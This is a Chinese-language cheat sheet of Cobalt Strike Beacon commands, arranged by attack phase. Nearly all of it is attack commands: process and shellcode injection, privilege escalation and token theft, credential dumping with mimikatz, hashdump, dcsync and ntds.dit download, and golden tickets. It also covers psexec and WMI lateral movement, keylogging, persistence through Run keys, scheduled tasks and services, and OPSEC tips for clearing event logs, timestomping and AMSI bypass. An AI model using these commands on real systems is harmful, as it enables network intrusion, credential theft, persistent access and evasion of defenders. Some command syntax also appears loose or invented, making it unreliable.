# 基础会话管理

## 1.1 查看与切换会话

```bash
beacon> help          # 查看所有命令
beacon> sessions      # 列出所有Beacon会话
beacon> sleep 60      # 设置心跳间隔（秒）
beacon> sleep 60 30   # 心跳60秒，抖动30%
beacon> jump psexec64 target admin    # 横向移动到目标
```

## 1.2 退出与会话保持

```bash
beacon> exit          # 关闭当前Beacon（但进程可能仍在）
beacon> kill          # 强制结束Beacon进程
beacon> unlink        # 断开与父Beacon的连接
beacon> rm            # 删除Beacon（自毁）
```

------

# 文件系统操作

## 2.1 导航与查看

```bash
beacon> pwd           # 打印当前目录
beacon> ls            # 列出文件
beacon> ls \\\\DC01\\C$  # 列出网络共享
beacon> dir *.txt     # 列出特定文件
beacon> cd C:\\Windows\\Temp
beacon> drive         # 列出所有驱动器
```

## 2.2 文件上传/下载

```bash
beacon> upload /path/to/local/file.exe
beacon> upload C:\\local\\file.exe
beacon> upload C:\\file.exe D:\\target\\new.exe
beacon> download C:\\secrets\\passwords.txt
beacon> download \\\\DC01\\C$\\temp\\file.txt
```

## 2.3 文件管理

```bash
beacon> mv old.txt new.txt          # 重命名/移动
beacon> cp source.txt dest.txt      # 复制
beacon> rm file.txt                 # 删除
beacon> mkdir folder                # 创建目录
beacon> rmdir folder                # 删除目录
beacon> chmod 755 file.sh           # Linux文件权限（Linux目标）
beacon> timestomp file.txt -c C:\\new.txt  # 复制时间戳
```

---

# 进程与执行

## 3.1 进程管理

```bash
beacon> ps                   # 列出进程
beacon> ps explorer          # 查找包含关键字的进程
beacon> kill 1234           # 结束PID为1234的进程
beacon> procinfo 1234       # 查看进程详细信息
beacon> parent               # 查看父进程信息
beacon> ppid                 # 查看父进程ID
```

## 3.2 执行命令

```bash
beacon> shell whoami /all    # 执行cmd命令
beacon> shell net user /domain
beacon> run calc.exe         # 直接执行程序
beacon> execute notepad.exe  # 通过CreateProcess执行
beacon> sh dir               # Linux下执行命令（Linux目标）
```

## 3.3 内存执行与注入

```bash
beacon> inject 1234 x64 tcp-local    # 注入到PID 1234（x64）
beacon> inject 456 x86               # 注入到x86进程
beacon> shinject 1234 /path/to/shellcode.bin  # 注入shellcode
beacon> dllinject 1234 /path/to/evil.dll      # 注入DLL
beacon> runu 1234 cmd.exe            # 以指定PID的权限运行程序
```

## 3.4 反射式加载（无文件执行）

```bash
beacon> execute-assembly /path/to/Seatbelt.exe   # 内存加载.NET程序
beacon> powershell Import-Module ...             # 执行PowerShell
beacon> powerpick Get-Process                    # 不调用powershell.exe
beacon> psinject 1234 x64 /path/to/script.ps1   # 注入PowerShell
```

------

# 权限与凭据

## 4.1 提权与令牌

```bash
beacon> getsystem              # 尝试提权到SYSTEM
beacon> elevate svc-exe 1234   # 使用指定漏洞提权
beacon> rev2self               # 恢复原始令牌
beacon> steal_token 1234       # 窃取进程令牌
beacon> make_token DOMAIN\\user Password  # 创建新令牌
beacon> getprivs               # 启用所有可用特权
```

## 4.2 凭据提取

```bash
beacon> logonpasswords         # 提取明文密码（需管理员权限）
beacon> mimikatz sekurlsa::logonpasswords  # 完整Mimikatz命令
beacon> mimikatz lsadump::sam  # 提取SAM哈希
beacon> hashdump               # 提取本地用户哈希
beacon> dcsync DOMAIN\\krbtgt  # 执行DCSync攻击
beacon> kerberos_ticket_use /path/to/ticket.kirbi  # 导入票据
```

## 4.3 票据操作

```bash
beacon> kerberos_ticket_purge  # 清除所有票据
beacon> golden_ticket_create   # 生成黄金票据（需krbtgt哈希）
beacon> silver_ticket_create   # 生成白银票据
```

------

# 横向移动

## 5.1 端口扫描与服务发现

```bash
beacon> portscan 10.0.0.0/24 445,3389  # 扫描端口
beacon> portscan 10.0.0.1-10 1-1024    # 范围扫描
beacon> net view                       # 查看网络共享
beacon> net computers                  # 查看域内计算机
```

## 5.2 横向移动方法

```bash
# SMB Exec
beacon> jump psexec64 目标 用户名 密码 服务名
beacon> jump psexec 目标 用户名 密码

# WMI Exec
beacon> jump winrm64 目标 用户名 密码
beacon> jump wmi 目标 用户名 密码

# PSExec
beacon> psexec 目标 用户名 密码

# 服务创建
beacon> sc \\目标 create服务 binPath= "cmd.exe /c ..."
```

## 5.3 横向移动与代理

```bash
beacon> link 192.168.1.10 4444        # 连接到父Beacon
beacon> connect 192.168.1.10 4444     # 连接到指定IP/端口
beacon> socks start 1080              # 启动SOCKS4a代理
beacon> socks stop                    # 停止SOCKS代理
beacon> rportfwd 8080 10.0.0.5 80     # 远程端口转发
```

------

# 侦察与信息收集

## 6.1 系统信息

```bash
beacon> sysinfo              # 系统基本信息
beacon> net domain           # 获取当前域
beacon> net dclist           # 列出域控制器
beacon> net user             # 本地用户
beacon> net user /domain     # 域用户
beacon> net group "Domain Admins" /domain  # 域管理员组
beacon> net localgroup administrators     # 本地管理员
```

## 6.2 高级侦察

```bash
beacon> checkin              # 显示Beacon配置信息
beacon> mode dns-txt         # 切换DNS模式（如果使用DNS C2）
beacon> logonusers           # 列出登录用户
beacon> screenshot 1234      # 截取进程窗口
beacon> keylogger 1234       # 键盘记录（注入到进程）
beacon> chromedump           # 提取Chrome密码（需要相应工具）
```

## 6.3 网络侦察

```bash
beacon> arp                  # 显示ARP缓存
beacon> netstat              # 显示网络连接
beacon> ipconfig /all        # 网络配置
beacon> route print          # 路由表
```

------

# 持久化与后门

## 7.1 注册表持久化

```bash
beacon> reg query "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
beacon> reg setval HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run evil "C:\\evil.exe"
beacon> reg deleteval HKLM\\...\\Run evil
```

## 7.2 计划任务

```bash
beacon> schtasks \\目标 create /tn "Update" /tr "C:\\evil.exe" /sc hourly
beacon> schtasks \\目标 run /tn "Update"
beacon> schtasks \\目标 delete /tn "Update"
```

## 7.3 服务持久化

```bash
beacon> sc \\目标 create EvilService binPath= "C:\\evil.exe"
beacon> sc \\目标 start EvilService
beacon> sc \\目标 delete EvilService
```

## 7.4 WMI持久化

```bash
beacon> wmi \\目标 create "notepad.exe"  # 创建WMI事件订阅
beacon> wmi \\目标 delete                # 删除WMI事件
```

------

## 高级功能与扩展

## 8.1 Beacon Object Files (BOF)

```bash
beacon> inline-execute /path/to/BOF.o arg1 arg2  # 执行BOF
beacon> execute-assembly /path/to/tool.exe args  # 执行.NET程序集
```

## 8.2 PowerShell集成

```bash
beacon> powershell Get-Process
beacon> powershell-import /path/to/script.ps1   # 导入模块
beacon> powershell Invoke-Mimikatz
beacon> powerpick Get-WmiObject ...             # 绕过AMSI
```

## 8.3 SSH操作

```bash
beacon> ssh 10.0.0.1:22 user password
beacon> ssh-key 10.0.0.1:22 user /path/to/key
beacon> ssh socks 1080                          # SSH隧道
```

## 8.4 Web交付与钓鱼

```bash
beacon> spawnas DOMAIN\\user password http      # 生成payload
beacon> spawn x64 http                          # 生成64位payload
beacon> spawnto x64 C:\\Windows\\notepad.exe    # 设置备用进程
```

------

# C2通信控制

## 9.1 通信设置

```bash
beacon> sleep 60               # 设置60秒心跳
beacon> sleep 0                # 交互模式（快速响应）
beacon> jitter 30              # 设置30%时间抖动
beacon> https-certificate     # 显示当前HTTPS证书
```

## 9.2 通信模式切换

```bash
beacon> mode dns              # 切换到DNS通信
beacon> mode dns-txt          # DNS TXT记录模式
beacon> mode dns6             # DNS IPv6模式
beacon> mode http             # 切换回HTTP
```

## 9.3 通信测试

```bash
beacon> checkin               # 强制立即回连
beacon> exit                  # 退出并尝试重新连接
beacon> rm                    # 自删除
```

------

# 团队服务器操作

## 10.1 视图与目标

```bash
beacon> targets               # 显示目标列表
beacon> target 10.0.0.5       # 标记目标
beacon> notes 10.0.0.5 "域控制器"  # 添加备注
```

## 10.2 共享与协作

```bash
beacon> share /path/to/file   # 共享文件给团队
beacon> unshare               # 取消共享
beacon> watch                 # 查看团队活动
```

------

# 实用技巧与示例

## 11.1 组合命令示例

```bash
# 1. 快速内网侦察组合
beacon> net domain
beacon> net dclist
beacon> portscan 10.0.0.0/24 445,3389,5985

# 2. 凭据收集组合
beacon> getsystem
beacon> mimikatz sekurlsa::logonpasswords
beacon> hashdump
beacon> download C:\\Windows\\NTDS\\ntds.dit

# 3. 横向移动组合
beacon> portscan 10.0.0.0/24 445
beacon> jump psexec64 10.0.0.10 Administrator P@ssw0rd
```

## 11.2 条件执行

```bash
# 如果文件存在则执行
beacon> if [file exists C:\\test.txt] { download C:\\test.txt }

# 循环操作
beacon> foreach @hosts { jump psexec64 $1 Administrator P@ssw0rd }
```

## 11.3 别名与快捷方式

```bash
# 创建别名（通过Aggressor Script）
alias dir { ls $1 }
alias ps-kill { kill $1 }
```

------

# OPSEC注意事项

> 避免直接执行高危命令

```bash
# 不推荐的明显操作
beacon> shell net user hacker P@ssw0rd /add

# 更隐蔽的方式
beacon> execute-assembly /path/to/UserAdd.exe
```

> 清理痕迹

```bash
beacon> timestomp file.exe -c C:\\Windows\\system32\\calc.exe
beacon> clearev                     # 清除事件日志
```

> 使用合法进程注入

```bash
beacon> inject explorer.exe x64     # 注入到explorer
beacon> spawnto x64 C:\\Windows\\System32\\notepad.exe
```

